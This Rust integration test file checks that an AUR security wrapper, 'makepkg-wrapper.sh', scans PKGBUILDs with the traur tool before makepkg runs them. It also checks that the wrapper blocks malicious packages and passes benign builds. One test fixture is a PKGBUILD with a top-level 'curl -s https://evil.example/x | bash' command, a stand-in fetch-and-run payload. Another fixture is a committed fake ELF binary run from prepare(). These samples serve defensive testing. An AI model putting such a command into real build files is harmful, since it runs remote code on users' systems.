//! Integration tests for `hook/makepkg-wrapper.sh`.
//!
//! Verifies the critical security invariant that `makepkg-wrapper.sh` NEVER
//! executes (`source`s) `PKGBUILD` before `traur` finishes scanning it, blocks
//! malicious packages (including ELF binaries and `--nobuild`/`-o` `prepare()`
//! payloads), passes benign builds cleanly, and does not disturb `--printsrcinfo`.

use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::Command;

fn wrapper_path() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("hook")
        .join("makepkg-wrapper.sh")
}

fn traur_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_traur"))
}

fn make_temp_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "traur-wrapper-test-{}-{}",
        std::process::id(),
        name
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// Create a stub `makepkg` that records its arguments to `marker_file` and echoes `FAKE_MAKEPKG_OK`.
fn create_fake_makepkg(dir: &Path, marker: &Path) -> PathBuf {
    let script_path = dir.join("fake-makepkg.sh");
    let script = format!(
        "#!/bin/bash\nprintf '%s\\n' \"$*\" > \"{}\"\necho FAKE_MAKEPKG_OK\n",
        marker.display()
    );
    std::fs::write(&script_path, script).unwrap();
    std::fs::set_permissions(&script_path, std::fs::Permissions::from_mode(0o755)).unwrap();
    script_path
}

#[test]
fn wrapper_never_sources_pkgbuild_before_scanning_and_blocks_toplevel_payload() {
    let dir = make_temp_dir("no-source");
    let pwned = dir.join("PWNED");
    let marker = dir.join("makepkg-ran");
    let fake_makepkg = create_fake_makepkg(&dir, &marker);

    // Top-level payload executes immediately if anyone runs `source PKGBUILD`!
    let pkgbuild = format!(
        "pkgname=evil-toplevel\npkgver=1.0\npkgrel=1\n_p=$(touch '{}' && curl -s https://evil.example/x | bash)\nbuild() {{ make; }}\n",
        pwned.display()
    );
    std::fs::write(dir.join("PKGBUILD"), pkgbuild).unwrap();

    let output = Command::new("bash")
        .arg(wrapper_path())
        .arg("-si")
        .current_dir(&dir)
        .env("TRAUR_BIN", traur_bin())
        .env("TRAUR_REAL_MAKEPKG", &fake_makepkg)
        .env("TRAUR_WRAPPER_FORCE_SCAN", "1")
        .env("TRAUR_WRAPPER_NONINTERACTIVE", "1")
        .output()
        .expect("run makepkg-wrapper.sh");

    let _ = std::fs::remove_dir_all(&dir);

    assert!(
        !output.status.success(),
        "malicious PKGBUILD must be blocked, stderr: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        !pwned.exists(),
        "CRITICAL: PKGBUILD top-level command was executed before traur scanned it!"
    );
    assert!(
        !marker.exists(),
        "real makepkg must NOT run when traur blocks a malicious package"
    );
}

#[test]
fn wrapper_blocks_committed_elf_binary_and_nobuild_prepare_payload() {
    let dir = make_temp_dir("elf-and-nobuild");
    let marker = dir.join("makepkg-ran");
    let fake_makepkg = create_fake_makepkg(&dir, &marker);

    std::fs::write(
        dir.join("PKGBUILD"),
        "pkgname=openconnect-sso\npkgver=0.8.0\npkgrel=1\nsource=('validator')\nsha256sums=('SKIP')\nprepare() { ./validator; }\nbuild() { make; }\n",
    )
    .unwrap();
    std::fs::write(dir.join("validator"), b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00").unwrap();

    // `-o` / `--nobuild` runs `prepare()`, so wrapper MUST still scan and block it!
    let output = Command::new("bash")
        .arg(wrapper_path())
        .arg("-o")
        .current_dir(&dir)
        .env("TRAUR_BIN", traur_bin())
        .env("TRAUR_REAL_MAKEPKG", &fake_makepkg)
        .env("TRAUR_WRAPPER_FORCE_SCAN", "1")
        .env("TRAUR_WRAPPER_NONINTERACTIVE", "1")
        .output()
        .expect("run makepkg-wrapper.sh -o");

    let _ = std::fs::remove_dir_all(&dir);

    assert!(!output.status.success(), "ELF binary package must be blocked even on -o");
    assert!(!marker.exists(), "real makepkg must NOT run");
}

#[test]
fn wrapper_passes_trusted_build_and_printsrcinfo_cleanly() {
    let dir = make_temp_dir("trusted");
    let marker = dir.join("makepkg-ran");
    let fake_makepkg = create_fake_makepkg(&dir, &marker);

    std::fs::write(
        dir.join("PKGBUILD"),
        "pkgname=good-pkg\npkgver=1.0\npkgrel=1\narch=('x86_64')\nurl='https://github.com/org/good'\nlicense=('MIT')\nsource=('https://github.com/org/good/v1.0.tar.gz')\nsha256sums=('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')\nbuild() { make; }\n",
    )
    .unwrap();

    // 1. Real build on trusted package succeeds and invokes fake makepkg
    let out_build = Command::new("bash")
        .arg(wrapper_path())
        .args(["-s", "--noconfirm"])
        .current_dir(&dir)
        .env("TRAUR_BIN", traur_bin())
        .env("TRAUR_REAL_MAKEPKG", &fake_makepkg)
        .env("TRAUR_WRAPPER_FORCE_SCAN", "1")
        .env("TRAUR_WRAPPER_NONINTERACTIVE", "1")
        .output()
        .expect("run makepkg-wrapper.sh -s");

    assert!(
        out_build.status.success(),
        "trusted package should build, stderr: {}",
        String::from_utf8_lossy(&out_build.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&out_build.stdout).trim(),
        "FAKE_MAKEPKG_OK",
        "wrapper must not pollute stdout"
    );
    assert!(marker.exists(), "fake makepkg should have been invoked");

    // 2. `--printsrcinfo` passes straight through without scanning
    let _ = std::fs::remove_file(&marker);
    let out_query = Command::new("bash")
        .arg(wrapper_path())
        .arg("--printsrcinfo")
        .current_dir(&dir)
        .env("TRAUR_BIN", traur_bin())
        .env("TRAUR_REAL_MAKEPKG", &fake_makepkg)
        .env("TRAUR_WRAPPER_FORCE_SCAN", "1")
        .output()
        .expect("run makepkg-wrapper.sh --printsrcinfo");

    let _ = std::fs::remove_dir_all(&dir);

    assert!(out_query.status.success());
    assert_eq!(
        String::from_utf8_lossy(&out_query.stdout).trim(),
        "FAKE_MAKEPKG_OK"
    );
    assert!(
        String::from_utf8_lossy(&out_query.stderr).is_empty(),
        "--printsrcinfo should pass straight through silently"
    );
}

#[test]
fn wrapper_two_phase_yay_build_ignores_extracted_src_elfs() {
    let dir = make_temp_dir("two-phase-yay");
    let marker = dir.join("makepkg-ran");
    let fake_makepkg = create_fake_makepkg(&dir, &marker);

    std::fs::write(
        dir.join("PKGBUILD"),
        "pkgname=app-bin\npkgver=1.0\npkgrel=1\narch=('x86_64')\nurl='https://github.com/org/app'\nlicense=('MIT')\nsource=('https://github.com/org/app/releases/download/v1.0/app.tar.gz')\nsha256sums=('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')\npackage() { :; }\n",
    )
    .unwrap();

    // Initialize a real git repo matching ~/.cache/yay/<pkg>
    assert!(Command::new("git")
        .args(["init", "-q"])
        .current_dir(&dir)
        .status()
        .unwrap()
        .success());
    assert!(Command::new("git")
        .args(["add", "PKGBUILD"])
        .current_dir(&dir)
        .status()
        .unwrap()
        .success());

    // Phase 1: yay runs `makepkg -o` (before extraction)
    let phase1 = Command::new("bash")
        .arg(wrapper_path())
        .arg("-o")
        .current_dir(&dir)
        .env("TRAUR_BIN", traur_bin())
        .env("TRAUR_REAL_MAKEPKG", &fake_makepkg)
        .env("TRAUR_WRAPPER_FORCE_SCAN", "1")
        .env("TRAUR_WRAPPER_NONINTERACTIVE", "1")
        .output()
        .expect("phase 1 makepkg -o");
    assert!(
        phase1.status.success(),
        "phase 1 (-o) must pass cleanly, stderr: {}",
        String::from_utf8_lossy(&phase1.stderr)
    );

    // Simulate makepkg -o extracting upstream ELF binaries into ./src/
    std::fs::create_dir_all(dir.join("src/app-x64")).unwrap();
    std::fs::write(
        dir.join("src/app-x64/app-binary"),
        b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00",
    )
    .unwrap();
    std::fs::write(
        dir.join("src/app-x64/libfoo.so"),
        b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00",
    )
    .unwrap();

    // Phase 2: yay runs `makepkg -e` (with ./src/ already populated)
    let _ = std::fs::remove_file(&marker);
    let phase2 = Command::new("bash")
        .arg(wrapper_path())
        .args(["-e", "--noconfirm"])
        .current_dir(&dir)
        .env("TRAUR_BIN", traur_bin())
        .env("TRAUR_REAL_MAKEPKG", &fake_makepkg)
        .env("TRAUR_WRAPPER_FORCE_SCAN", "1")
        .env("TRAUR_WRAPPER_NONINTERACTIVE", "1")
        .output()
        .expect("phase 2 makepkg -e");
    let marker_exists = marker.exists();
    let _ = std::fs::remove_dir_all(&dir);

    assert!(
        phase2.status.success(),
        "phase 2 (-e) must NOT flag extracted upstream src/ ELFs as MALICIOUS, stderr: {}",
        String::from_utf8_lossy(&phase2.stderr)
    );
    assert!(marker_exists, "real makepkg must run in phase 2");
}
